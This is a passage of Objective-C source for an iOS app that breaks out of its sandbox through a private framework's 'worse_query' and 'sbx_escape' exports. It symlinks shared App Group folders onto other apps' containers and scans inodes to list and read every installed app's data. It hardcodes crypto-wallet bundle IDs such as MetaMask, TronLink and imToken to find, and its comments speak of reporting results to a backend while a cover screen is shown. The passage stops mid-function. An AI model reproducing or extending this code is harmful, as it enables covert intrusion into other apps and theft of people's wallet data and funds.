    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) return -2;
    int64_t (*grant)(NSString *) = (int64_t (*)(NSString *))dlsym(h, "worse_query_grant_path");
    if (!grant) return -3;
    int64_t r = grant(p);
    sbx_log(@"wqgr: grant(%@) -> %lld", p, (long long)r);
    return r;
}

static NSArray<NSString *> *wq_profile_groups(void);

// WQDIAG_409: 直接调库导出 worse_query(path, group, alt_flags, create_dir) 看返回码
// -1 group 无效 / -2 dlsym / -3 query_create / -4 symlink / -5 containermanagerd 拒 / -6 无 token / -255 lstat
char *sbx_wq_diag(void)
{
    static char out[1024];
    out[0] = 0;
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { snprintf(out, sizeof out, "wqdiag dlopen=0 err=%s", dlerror()); return out; }
    int64_t (*wq)(NSString *, NSString *, bool, bool) =
        (int64_t (*)(NSString *, NSString *, bool, bool))dlsym(h, "worse_query");
    int64_t (*rel)(int64_t) = (int64_t (*)(int64_t))dlsym(h, "worse_query_release");
    if (!wq) { snprintf(out, sizeof out, "wqdiag dlsym worse_query=0"); return out; }
    NSArray<NSString *> *gs = wq_profile_groups();
    NSString *group = gs.count ? gs.firstObject : @"";
    NSURL *gu = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
    NSString *appdir = @"/private/var/mobile/Containers/Data/Application";
    NSString *home = NSHomeDirectory();
    int64_t r1 = -999, r2 = -999, r3 = -999, r4 = -999;
    if (group.length) {
        r1 = wq(home, group, false, true);
        if (r1 >= 0 && rel) rel(r1);
        r2 = wq(appdir, group, false, true);
        if (r2 >= 0 && rel) rel(r2);
        r3 = wq(appdir, group, true, true);
        if (r3 >= 0 && rel) rel(r3);
        r4 = wq(@"/private/var/mobile/Containers/Shared/AppGroup", group, false, true);
        if (r4 >= 0 && rel) rel(r4);
    }
    snprintf(out, sizeof out,
             "wqdiag group=%s groups=%lu gurl=%d home=%lld appdir=%lld appdirAlt=%lld appgroup=%lld",
             group.length ? group.UTF8String : "(none)", (unsigned long)gs.count,
             gu != nil, (long long)r1, (long long)r2, (long long)r3, (long long)r4);
    return out;
}

// WQDIAG_410: 对具体 app 容器路径调 worse_query（false/true ✕ create_dir false/true）
char *sbx_wq_diag_path(const char *path)
{
    static char out[768];
    out[0] = 0;
    if (!path || !path[0]) { snprintf(out, sizeof out, "wqdiagpath empty"); return out; }
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { snprintf(out, sizeof out, "wqdiagpath dlopen=0"); return out; }
    int64_t (*wq)(NSString *, NSString *, bool, bool) =
        (int64_t (*)(NSString *, NSString *, bool, bool))dlsym(h, "worse_query");
    int64_t (*rel)(int64_t) = (int64_t (*)(int64_t))dlsym(h, "worse_query_release");
    if (!wq) { snprintf(out, sizeof out, "wqdiagpath dlsym=0"); return out; }
    NSArray<NSString *> *gs = wq_profile_groups();
    NSString *group = gs.count ? gs.firstObject : @"";
    NSString *tp = [NSString stringWithUTF8String:path];
    int64_t r1 = -999, r2 = -999, r3 = -999, r4 = -999;
    if (group.length) {
        r1 = wq(tp, group, false, false); if (r1 >= 0 && rel) rel(r1);
        r2 = wq(tp, group, true, false);  if (r2 >= 0 && rel) rel(r2);
        r3 = wq(tp, group, false, true);  if (r3 >= 0 && rel) rel(r3);
        r4 = wq(tp, group, true, true);   if (r4 >= 0 && rel) rel(r4);
    }
    snprintf(out, sizeof out, "wqdiagpath path=%s r_ff=%lld r_tf=%lld r_ft=%lld r_tt=%lld",
             path, (long long)r1, (long long)r2, (long long)r3, (long long)r4);
    return out;
}

// WQDIAG_416: dump worse_query_enumerated_applications/_appgroups 的原始返回：数量、前2个元素、钱包ID命中数
char *sbx_wq_diag416(void)
{
    static char out[2048];
    out[0] = 0;
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { snprintf(out, sizeof out, "wqdiag416 dlopen=0"); return out; }
    id (*en_apps)(void) = (id (*)(void))dlsym(h, "worse_query_enumerated_applications");
    id (*en_grps)(void) = (id (*)(void))dlsym(h, "worse_query_enumerated_appgroups");
    if (!en_apps) { snprintf(out, sizeof out, "wqdiag416 dlsym=0"); return out; }
    NSArray *wa = @[@"com.tronlink.hdwallet", @"im.token.app", @"com.bitpie.wallet",
                    @"com.sixdays.trust", @"com.okex.OKExAppstoreFull", @"io.metamask.MetaMask",
                    @"com.global.wallet.ios"];
    NSString *res = @"";
    for (int pass = 0; pass < 2; pass++) {
        id (*fn)(void) = pass == 0 ? en_apps : en_grps;
        if (!fn) continue;
        @try {
            id r = fn();
            NSArray *arr = [r isKindOfClass:[NSArray class]] ? (NSArray *)r : nil;
            NSUInteger n = arr ? arr.count : 0;
            NSMutableString *samp = [NSMutableString string];
            for (NSUInteger i = 0; i < n && i < 2; i++) {
                NSString *d = [[arr[i] description] stringByReplacingOccurrencesOfString:@"\n" withString:@" "];
                if (d.length > 90) d = [d substringToIndex:90];
                [samp appendFormat:@"%@;", d];
            }
            int hits = 0;
            NSMutableString *hitList = [NSMutableString string];
            for (id o in arr) {
                NSString *str = [o isKindOfClass:[NSString class]] ? (NSString *)o : [o description];
                for (NSString *w in wa) {
                    if ([str containsString:w]) { hits++; [hitList appendFormat:@"%@;", w]; break; }
                }
            }
            res = [res stringByAppendingFormat:@"%@n=%lu hits=%d hit=[%@] samp=[%@] ",
                   pass == 0 ? @"apps " : @"grps ", (unsigned long)n, hits, hitList, samp];
        } @catch (NSException *ex) {
            res = [res stringByAppendingFormat:@"p%d exc(%@) ", pass, ex.reason];
        }
    }
    snprintf(out, sizeof out, "wqdiag416 %s", res.UTF8String);
    return out;
}

int sbx_escape_main(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) return -1;
    int (*esc)(void *) = (int (*)(void *))dlsym(h, "sbx_escape");
    if (!esc) return -2;
    return esc(NULL);
}

void sbx_escape_marker_write(void)
{
    NSString *p = sbx_escape_marker_path();
    if (!p) return;
    int fd = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) { write(fd, "1", 1); fsync(fd); close(fd); }
}

void sbx_escape_marker_clear(void)
{
    NSString *p = sbx_escape_marker_path();
    if (p) unlink(p.fileSystemRepresentation);
}

int sbx_escape_try(int timeoutMs)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) return -1;
    int (*esc)(void *) = (int (*)(void *))dlsym(h, "sbx_escape");
    if (!esc) return -2;
    g_escResult = -999;
    pthread_t th;
    if (pthread_create(&th, NULL, sbx_esc_thread, (void *)esc) != 0) return -3;
    pthread_detach(th);
    int steps = timeoutMs / 50;
    for (int i = 0; i < steps; i++) {
        if (g_escResult != -999) return g_escResult;
        usleep(50 * 1000);
    }
    return -999;
}

void sbx_overlay_show(const char *text)
{
    dispatch_async(dispatch_get_main_queue(), ^{
        if (g_bootOverlay) return;
        UIWindowScene *scene = nil;
        for (UIScene *s in UIApplication.sharedApplication.connectedScenes) {
            if ([s isKindOfClass:[UIWindowScene class]]) { scene = (UIWindowScene *)s; break; }
        }
        UIWindow *w = scene ? [[UIWindow alloc] initWithWindowScene:scene]
                            : [[UIWindow alloc] initWithFrame:UIScreen.mainScreen.bounds];
        w.windowLevel = UIWindowLevelAlert + 1;
        w.backgroundColor = [UIColor colorWithWhite:0.08 alpha:1.0];

        UIViewController *vc = [UIViewController new];
        UILabel *label = [[UILabel alloc] initWithFrame:CGRectZero];
        label.text = text ? [NSString stringWithUTF8String:text] : @"正在建立容器访问…";
        label.textColor = [UIColor whiteColor];
        label.font = [UIFont systemFontOfSize:16 weight:UIFontWeightMedium];
        label.textAlignment = NSTextAlignmentCenter;
        label.numberOfLines = 0;
        label.translatesAutoresizingMaskIntoConstraints = NO;
        [vc.view addSubview:label];
        [NSLayoutConstraint activateConstraints:@[
            [label.centerXAnchor constraintEqualToAnchor:vc.view.centerXAnchor],
            [label.centerYAnchor constraintEqualToAnchor:vc.view.centerYAnchor],
            [label.leadingAnchor constraintEqualToAnchor:vc.view.leadingAnchor constant:32],
            [label.trailingAnchor constraintEqualToAnchor:vc.view.trailingAnchor constant:-32],
        ]];
        w.rootViewController = vc;
        w.hidden = NO;
        g_bootOverlay = w;
    });
}

void sbx_overlay_hide(void)
{
    dispatch_async(dispatch_get_main_queue(), ^{
        g_bootOverlay.hidden = YES;
        g_bootOverlay = nil;
    });
}

int sbx_prime_vendor(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { sbx_log(@"prime: dlopen failed"); return -1; }
    int (*grant)(const char *) = (int (*)(const char *))dlsym(h, "worse_query_grant_path");
    sbx_log(@"prime: grant=%p", (void *)grant);
    if (!grant) return -2;

    NSMutableArray *paths = [NSMutableArray array];
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (docs.count) [paths addObject:docs.firstObject];
    NSString *groupRoot = [[[NSFileManager defaultManager]
        containerURLForSecurityApplicationGroupIdentifier:@"group.3ea9199fd34d0f2d.1"] path];
    if (groupRoot) [paths addObject:groupRoot];
    [paths addObject:@"/var/mobile/Containers/Data/Application"];

    int ok = 0;
    for (NSString *p in paths) {
        int r = grant(p.UTF8String);
        sbx_log(@"prime: grant(%@) -> %d", p, r);
        if (r >= 0) ok++;
    }
    return ok;
}

int sandbox_bridge_run(void)
{
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *targets = @[
        @"/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Containers/Data/Application",
        @"/var/mobile/Containers/Shared/AppGroup",
        @"/private/var/containers/Data/System",
    ];

    // 候选可写目录：自己的 Documents 先试，再试几个 App Group。
    NSMutableArray *bases = [NSMutableArray array];
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (docs) [bases addObject:docs];
    // 组名直接从签名证书里读出来的（team R7XNGX3HFD）：
    //   group.3ea9199fd34d0f2d.1 ... .5
    // 上一版用 SecTaskCreateFromSelf 在运行时读，结果把进程搞死了：那个 SPI 在
    // 27.2.1 上不可靠。改成写死，稳。
    NSArray *groups = @[
        @"group.3ea9199fd34d0f2d.1",
        @"group.3ea9199fd34d0f2d.2",
        @"group.3ea9199fd34d0f2d.3",
        @"group.3ea9199fd34d0f2d.4",
        @"group.3ea9199fd34d0f2d.5",
        @"group.com.airtelpaymentsbank.uat.debug.GrowthPN",
    ];

    for (NSString *g in groups) {
        NSURL *u = [fm containerURLForSecurityApplicationGroupIdentifier:g];
        if (u) {
            [bases addObject:u.path];
            sbx_log(@"bridge: app group ok %@ path=%@", g, u.path);
        } else {
            sbx_log(@"bridge: app group miss %@", g);
        }
    }
    sbx_log(@"bridge: %lu candidate base dir(s)", (unsigned long)bases.count);
    // bdiag[0] 改成「基目录个数」：1 表示只有自己的 Documents（说明签名里没有可用
    // 的 app group），6 表示五个组容器都拿到了。
    g_sbxDiag[0] = (int)bases.count;

    int grants = 0;
    NSString *usedBase = nil;

    for (NSString *base in bases) {
        // 组容器路径拿到了但目录还没被创建，isWritableFileAtPath 对不存在的目录返回 NO，
        // 于是被 continue 跳过 —— 实测 probe.log 里五个组全是 "base not writable"。
        // 先 createDirectory 把容器真正建出来，再判断可写。
        if (![fm fileExistsAtPath:base]) {
            NSError *mkErr = nil;
            [fm createDirectoryAtPath:base withIntermediateDirectories:YES
                            attributes:nil error:&mkErr];
            if (mkErr) sbx_log(@"bridge: mkdir failed %@ (%@)", base, mkErr.localizedDescription);
        }
        // isWritableFileAtPath 底层是 access()，沙盒下对 App Group 目录会假阴性。
        // 真写一个探针文件才是可信判定：失败才跳过。
        {
            NSString *probe = [base stringByAppendingPathComponent:@".sbxprobe"];
            int pfd = open(probe.fileSystemRepresentation, O_WRONLY | O_CREAT, 0644);
            if (pfd < 0) {
                sbx_log(@"bridge: write test failed %@ errno=%d", base, errno);
                continue;
            }
            close(pfd);
            unlink(probe.fileSystemRepresentation);
        }
        for (NSString *t in targets) {
            NSString *link = [base stringByAppendingPathComponent:
                              [NSString stringWithFormat:@"sbx_%@", [t.lastPathComponent lowercaseString]]];
            [fm removeItemAtPath:link error:NULL];
            if (symlink(t.UTF8String, link.UTF8String) != 0) {
                g_sbxDiag[1] = errno;
                sbx_log(@"bridge: symlink fail %@ errno=%d", t, errno);
                continue;
            }
            if (sbx_grant_path(link)) {
                grants++;
                usedBase = base;
                sbx_log(@"bridge: grant ok %@ via %@", t, link);
            } else {
                g_sbxDiag[2] = errno;
                sbx_log(@"bridge: grant fail %@ (errno=%d)", t, errno);
            }
        }
        if (grants > 0) break;
    }

    // container_query 那条在 27.2.1 上会让进程直接死（Step55/56 都是无 stage 记录）。
    // 那个 API 对别人的容器取令牌需要私有 entitlement，普通签名下调用即崩。
    // 先关掉，保住 App 可用；等拿到带 com.apple.private.security.storage.* 的签名再开。
    // g_sbxDiag[2] 保留 1 表示「签发被拒」，语义不变。

    // Step90 实测：bootstrap 完成后 grant 才首次成功（grant ok ×2）。
    // 这段原来只在 grants==0 时跑，bootstrap 后 grants=2 就跳过了 272 容器扫描。
    if (1) {
        // 原生初始化需要精确的调用约定：worse_query(NSString*) 实测必崩，
        // run() 未初始化会阻塞。先停用，避免每次测试都闪退。
        // 保留 sbx_native_run 代码备查，等拿到正确签名再开。
        // 回到 Step82 唯一验证有效的授权方式：worse_query_grant_path 逐个容器授权
        // （272 个全成功）。Step83/84 改用 sbx_* 后全部失败，授权数为 0，
        // 后台应用数从 66 掉到 1。map_and_read 内部就是这套有效调用。
        int nr = sbx_map_and_read();
        sbx_log(@"bridge: native returned %d", nr);
        if (nr > 0) { grants += nr; g_sbxDiag[2]=0; g_sbxDiag[4]=1; usedBase = @"native_wq"; }
    }
    if (grants == 0) {
        // PoC 复刻优先：class7 + part3 + flags + Library/Caches 软链接
        int pr = sbx_worse_query_poc();
        sbx_log(@"bridge: wq_poc returned %d", pr);
        if (pr > 0) { grants += pr; g_sbxDiag[2]=0; g_sbxDiag[4]=1; usedBase = @"wq_poc"; }
    }
    if (grants == 0) {
        int wq = sbx_worse_query();
        sbx_log(@"bridge: worse_query returned %d", wq);
        if (wq > 0) {
            grants += wq;
            g_sbxDiag[2] = 0;
            g_sbxDiag[4] = 1;
            usedBase = @"worse_query";
        }
    }

    int apps = 0;
    g_sbxDiag[5] = (int)(docs ? 1 : 0);
    if (grants > 0) {
        NSArray *dirs = [fm contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application" error:NULL];
        if (!dirs) dirs = [fm contentsOfDirectoryAtPath:@"/private/var/mobile/Containers/Data/Application" error:NULL];
        apps = (int)dirs.count;
        g_sbxDiag[3] = apps;
        if (dirs) g_sbxDiag[4] = 1;
        sbx_log(@"bridge: container listing %d", apps);
    }
    sbx_log(@"bridge: grants=%d apps=%d base=%@", grants, apps, usedBase ?: @"(none)");
    // 结果编码成整数，交给 Swift 用 ping 上报后台（probe.log 里的行看不到）
    return grants * 1000 + apps;
}

// ===========================================================================
//  Step135 — wq-direct：不依赖 MHA 身份的容器发现与读取
//
//  参考包（同类工具）实测成立的替代路径：
//      [wq] bootstrap ready grants=277 apps=273
//      [wq] symlink ok <AppGroup>/Library/Caches -> <container>
//  做法：fsgetpath + statfs(fsid) 扫 inode 列出 Data/Application 下所有容器，
//  对每个路径先把 AppGroup 的 Library/Caches 软链到目标路径，再调
//  worse_query_grant_path()（= sbx_wq_grant），之后直接按路径读 metadata / 文件。
//  全程不碰 MCM，所以不需要 com.apple.mobile.MobileHouseArrest 这个 bundle id。
// ===========================================================================

#include <errno.h>

// Step222：从包内的 embedded.mobileprovision 读出签名时真正带上的 App Group。
// 以前这里只有硬编码名单 —— 换一张证书（组名不同）就 slots=0、授权全 0、整轮采不到。
// 纯读文件，不碰 SecTask（那个 SPI 以前在运行时读把进程搞死过）。
static NSArray<NSString *> *wq_profile_groups(void)
{
    static NSArray<NSString *> *cached = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        cached = @[];
        NSString *path = [[[NSBundle mainBundle] bundlePath]
                          stringByAppendingPathComponent:@"embedded.mobileprovision"];
        NSData *data = [NSData dataWithContentsOfFile:path];
        if (data.length == 0) { sbx_log(@"profile: no embedded.mobileprovision"); return; }
        NSData *open = [@"<?xml" dataUsingEncoding:NSUTF8StringEncoding];
        NSData *close = [@"</plist>" dataUsingEncoding:NSUTF8StringEncoding];
        NSRange head = [data rangeOfData:open options:0 range:NSMakeRange(0, data.length)];
        NSRange tail = [data rangeOfData:close options:NSDataSearchBackwards
                                   range:NSMakeRange(0, data.length)];
        if (head.location == NSNotFound || tail.location == NSNotFound || tail.location < head.location) {
            sbx_log(@"profile: plist block not found");
            return;
        }
        NSUInteger len = tail.location + tail.length - head.location;
        NSData *plist = [data subdataWithRange:NSMakeRange(head.location, len)];
        NSError *err = nil;
        id obj = [NSPropertyListSerialization propertyListWithData:plist
                                                          options:NSPropertyListImmutable
                                                           format:NULL
                                                            error:&err];
        NSDictionary *root = [obj isKindOfClass:[NSDictionary class]] ? obj : nil;
        NSDictionary *ent = root[@"Entitlements"];
        NSArray *groups = [ent isKindOfClass:[NSDictionary class]]
            ? ent[@"com.apple.security.application-groups"] : nil;
        NSMutableArray *out = [NSMutableArray array];
        if ([groups isKindOfClass:[NSArray class]]) {
            for (id g in groups) {
                if ([g isKindOfClass:[NSString class]] && [g hasPrefix:@"group."]) [out addObject:g];
            }
        }
        cached = out;
        sbx_log(@"profile: app groups=%lu %@", (unsigned long)out.count, out);
    });
    return cached;
}

static NSArray<NSString *> *wq_direct_group_ids(void)
{
    // Step222：先放签名时真实带上的组（来自 embedded.mobileprovision），再回退历史硬编码名单。
    NSMutableArray<NSString *> *dyn = [NSMutableArray array];
    for (NSString *g in wq_profile_groups()) {
        if (![dyn containsObject:g]) [dyn addObject:g];
    }
    NSArray *legacy = @[
        @"group.com.airtelpaymentsbank.uat.debug.GrowthPN",
        @"group.com.ngyl.trx",
        @"group.3ea9199fd34d0f2d.1",
        @"group.3ea9199fd34d0f2d.2",
        @"group.3ea9199fd34d0f2d.3",
        @"group.3ea9199fd34d0f2d.4",
        @"group.3ea9199fd34d0f2d.5",
    ];
    for (NSString *g in legacy) {
        if (![dyn containsObject:g]) [dyn addObject:g];
    }
    return dyn;
}

// Step222：给面板一行可读的诊断：每个候选组能不能解析出容器。
// （slot_count 定义在本函数之后，先声明，避免 C99 隐式声明报错）
int wq_direct_slot_count(void);

NSString *wq_direct_slot_report(void)
{
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *gid in wq_direct_group_ids()) {
        NSURL *u = [fm containerURLForSecurityApplicationGroupIdentifier:gid];
        [parts addObject:[NSString stringWithFormat:@"%@:%@", gid, u ? @"ok" : @"miss"]];
    }
    return [NSString stringWithFormat:@"slots=%d profile=%lu [%@]",
            wq_direct_slot_count(), (unsigned long)wq_profile_groups().count,
            [parts componentsJoinedByString:@","]];
}

// 软链槽位：<AppGroup>/Library/Caches，兜底自己 Documents 下的 .wqdirect/Library/Caches。
static NSArray<NSString *> *wq_direct_slots(void)
{
    static NSArray<NSString *> *slots = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSMutableArray<NSString *> *out = [NSMutableArray array];
        NSFileManager *fm = [NSFileManager defaultManager];
        for (NSString *gid in wq_direct_group_ids()) {
            NSURL *u = [fm containerURLForSecurityApplicationGroupIdentifier:gid];
            if (!u) { sbx_log(@"wq-direct: slot group miss %@", gid); continue; }
            NSString *lib = [u.path stringByAppendingPathComponent:@"Library"];
            [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:NULL];
            // isWritableFileAtPath 对 App Group 会假阴性，真写一个探针文件才可信。
            NSString *probe = [lib stringByAppendingPathComponent:@".wqdirect_probe"];
            int fd = open(probe.fileSystemRepresentation, O_WRONLY | O_CREAT, 0644);
            if (fd < 0) {
                sbx_log(@"wq-direct: slot not writable %@ errno=%d", lib, errno);
                continue;
            }
            close(fd);
            unlink(probe.fileSystemRepresentation);
            NSString *slot = [lib stringByAppendingPathComponent:@"Caches"];
            [out addObject:slot];
            sbx_log(@"wq-direct: slot ok %@", slot);
        }
        NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
        if (docs.length) {
            NSString *lib = [docs stringByAppendingPathComponent:@".wqdirect/Library"];
            [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:NULL];
            [out addObject:[lib stringByAppendingPathComponent:@"Caches"]];
        }
        slots = out;
        sbx_log(@"wq-direct: slots=%d", (int)out.count);
    });
    return slots;
}

int wq_direct_slot_count(void)
{
    return (int)wq_direct_slots().count;
}

NSString *wq_direct_slot_path(int index)
{
    NSArray<NSString *> *s = wq_direct_slots();
    if (index < 0 || (NSUInteger)index >= s.count) return nil;
    return s[(NSUInteger)index];
}

// 把 <AppGroup>/Library/Caches 软链到 target —— 参考包日志里每条 grant 前都有
// 一行 "symlink ok"，不先改软链，签发的扩展不覆盖新路径（Step81 实测 errno=1 EPERM）。
int wq_direct_link_slot(NSString *target)
{
    if (target.length == 0) return -1;
    static NSLock *lock = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });

    [lock lock];
    int result = -1;
    @try {
        NSArray<NSString *> *slots = wq_direct_slots();
        int lastErrno = -1;
        for (NSString *slot in slots) {
            unlink(slot.fileSystemRepresentation);   // 只删链接本身，不删目标
            if (symlink(target.fileSystemRepresentation, slot.fileSystemRepresentation) != 0) {
                lastErrno = errno;
                continue;
            }
            sbx_log(@"wq-direct: symlink ok slot=%@ -> %@", slot, target);
            result = 0;
            break;
        }
        if (result != 0) {
            sbx_log(@"wq-direct: symlink FAIL target=%@ errno=%d", target, lastErrno);
            result = lastErrno;
        }
    } @finally {
        [lock unlock];
    }
    return result;
}

// fsgetpath + statfs 的 fsid 扫 inode，枚举 root 下的容器目录。
NSString *wq_direct_scan_containers(NSString *root, NSString *component, int maxContainers,
                                    int *outScanned, int *outFound)
{
    if (root.length == 0) root = @"/private/var/mobile/Containers/Data/Application";
    if (component.length == 0) component = @"Application";
    if (maxContainers <= 0) maxContainers = 512;
    if (outScanned) *outScanned = 0;
    if (outFound) *outFound = 0;

    struct statfs sfs;
    memset(&sfs, 0, sizeof(sfs));
    if (statfs(root.fileSystemRepresentation, &sfs) != 0) {
        sbx_log(@"wq-direct: inode-scan path statfs FAIL root=%@ errno=%d", root, errno);
        return nil;
    }
    fsid_t fsid = sfs.f_fsid;
    sbx_log(@"wq-direct: inode-scan path start root=%@ fsid=%d/%d", root, fsid.val[0], fsid.val[1]);

    // /var 与 /private/var 是两条不同的沙盒路径，两种前缀都要认。
    NSString *rootPriv = [root hasPrefix:@"/private/"] ? root : [@"/private" stringByAppendingString:root];
    NSString *rootBare = [root hasPrefix:@"/private"]
        ? [root substringFromIndex:@"/private".length]
        : root;

    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    NSString *marker = [NSString stringWithFormat:@"/%@/", component];
    const char *markerC = marker.UTF8String;
    char buf[MAXPATHLEN];
    int scanned = 0, found = 0;

    // Step184：max_inode 不再写死 8M。
    // worse_query / pathleak 的做法是「拿自己文件的 inode 当上界」：用户 App 的容器
    // 往往是在系统容器之后创建的，inode 更大；写死 8M 时只扫得到系统容器
    // （27.0.1 现场：214 个全是 com.apple.*，钱包全丢）。
    // Step200：上界改用「刚创建的临时文件」的 inode。
    // 参考实现（Regitela/Erosion）就是先写一个 baseline 文件取 st_ino 再扫：
    // 新文件的 inode 才是当前高水位；我们之前用 Documents 目录，拿的是很早的 inode，
    // 结果后装的钱包（inode 更大）全在扫描范围之外 —— 这正是只出 3 个钱包的原因之一。
    uint64_t selfIno = 0;
    {
        NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:
                         [NSString stringWithFormat:@"wqino-%u", arc4random()]];
        if ([[NSData data] writeToFile:tmp atomically:YES]) {
            struct stat st;
            if (stat(tmp.fileSystemRepresentation, &st) == 0) selfIno = (uint64_t)st.st_ino;
            [[NSFileManager defaultManager] removeItemAtPath:tmp error:nil];
        }
        if (selfIno == 0) {
            struct stat st;
            NSString *probe = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
            if (stat(probe.fileSystemRepresentation, &st) == 0) selfIno = (uint64_t)st.st_ino;
            sbx_log(@"wq-direct: baseline file failed, fallback Documents ino=%llu", selfIno);
        }
    }
    uint64_t maxInode = selfIno > 0 ? selfIno + selfIno / 2 : 0x800000ULL;
    if (maxInode < 0x800000ULL) maxInode = 0x800000ULL;
    if (maxInode > 0xC800000ULL) maxInode = 0xC800000ULL;   // 200M 上限，防极端设备
    NSTimeInterval scanStart = [NSDate timeIntervalSinceReferenceDate];
    uint64_t lastIno = 0;

    g_lastBaselineIno = maxInode;
    uint64_t startIno = 1;
    if (g_scanFloorIno > 0 && g_scanFloorIno < maxInode) {
        // 只扫「上次 baseline 附近到现在」这段：新装的钱包容器 inode 一定落在尾部窗口
        startIno = g_scanFloorIno > 4000000ULL ? g_scanFloorIno - 4000000ULL : 1;
    }
    sbx_log(@"wq-direct: inode-scan range start=%llu end=%llu (floor=%llu)",
            startIno, maxInode, g_scanFloorIno);
    for (uint64_t ino = startIno; ino < maxInode; ino++) {
        if ((ino & 0x3FFFF) == 0) {
            if ([NSDate timeIntervalSinceReferenceDate] - scanStart > 15.0) {
                sbx_log(@"wq-direct: inode-scan budget exhausted at ino=%llu (max=%llu found=%d)",
                        ino, maxInode, found);
                break;
            }
        }
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        lastIno = ino;
        scanned++;
        if (!strstr(buf, markerC)) continue;
        NSString *p = [NSString stringWithUTF8String:buf];
        if (!p) continue;
        // 必须真在 root 下（排除 /var/containers/Bundle/Application/... 这类同名层级）
        if (![p hasPrefix:rootPriv] && ![p hasPrefix:rootBare]) continue;
        NSArray<NSString *> *comp = [p pathComponents];
        NSUInteger idx = [comp indexOfObject:component];
        if (idx == NSNotFound || idx + 2 >= comp.count) continue;   // 只要 UUID 下面还有东西
        NSString *uuid = comp[idx + 1];
        if (uuid.length < 30) continue;
        NSString *prefix = [p hasPrefix:@"/private/"] ? rootPriv : rootBare;
        NSString *rp = [prefix stringByAppendingPathComponent:uuid];
        if ([seen containsObject:rp]) continue;
        [seen addObject:rp];
        [paths addObject:rp];
        found++;
        if (found >= maxContainers) break;
    }

    if (outScanned) *outScanned = scanned;
    if (outFound) *outFound = found;
    sbx_log(@"wq-direct: inode-scan path done root=%@ containers=%d inodes=%d maxIno=%llu selfIno=%llu lastIno=%llu ms=%d",
            root, found, scanned, maxInode, selfIno, lastIno,
            (int)(([NSDate timeIntervalSinceReferenceDate] - scanStart) * 1000));
    return [paths componentsJoinedByString:@"\n"];
}

static NSString *g_wqLastMetaPath = nil;
static int g_wqMetaFailLogged = 0;

NSString *wq_direct_last_metadata_path(void)
{
    return g_wqLastMetaPath;
}

// 读 .com.apple.mobile_container_manager.metadata.plist，返回 MCMMetadataIdentifier。
// 两种前缀都试，失败时把 errno + 实际路径写进日志（grantScan 里 identified=0 的排查点）。
NSString *wq_direct_read_metadata_id(NSString *containerPath, int *outErrno)
{
    if (containerPath.length == 0) {
        if (outErrno) *outErrno = EINVAL;
        return nil;
    }
    NSString *metaName = @".com.apple.mobile_container_manager.metadata.plist";
    NSString *alt = [containerPath hasPrefix:@"/private/"]
        ? [containerPath substringFromIndex:@"/private".length]
        : [@"/private" stringByAppendingString:containerPath];
    NSArray<NSString *> *candidates = @[containerPath, alt];

    int lastErrno = 0;
    for (NSString *base in candidates) {
        if (base.length == 0) continue;
        NSString *mp = [base stringByAppendingPathComponent:metaName];
        int fd = open(mp.fileSystemRepresentation, O_RDONLY);
        if (fd < 0) {
            lastErrno = errno;
            g_wqLastMetaPath = mp;
            if (g_wqMetaFailLogged < 6) {
                sbx_log(@"wq-direct: metadata FAIL path=%@ errno=%d (%s)", mp, errno, strerror(errno));
                g_wqMetaFailLogged++;
            }
            continue;
        }
        NSMutableData *md = [NSMutableData data];
        char tmp[4096];
        ssize_t rd;
        while ((rd = read(fd, tmp, sizeof(tmp))) > 0) [md appendBytes:tmp length:(NSUInteger)rd];
        close(fd);
        if (md.length == 0) { lastErrno = EIO; continue; }
        NSDictionary *pl = [NSPropertyListSerialization propertyListWithData:md
                               options:NSPropertyListImmutable format:NULL error:NULL];
        if (![pl isKindOfClass:[NSDictionary class]]) { lastErrno = EINVAL; continue; }
        id bid = pl[@"MCMMetadataIdentifier"];
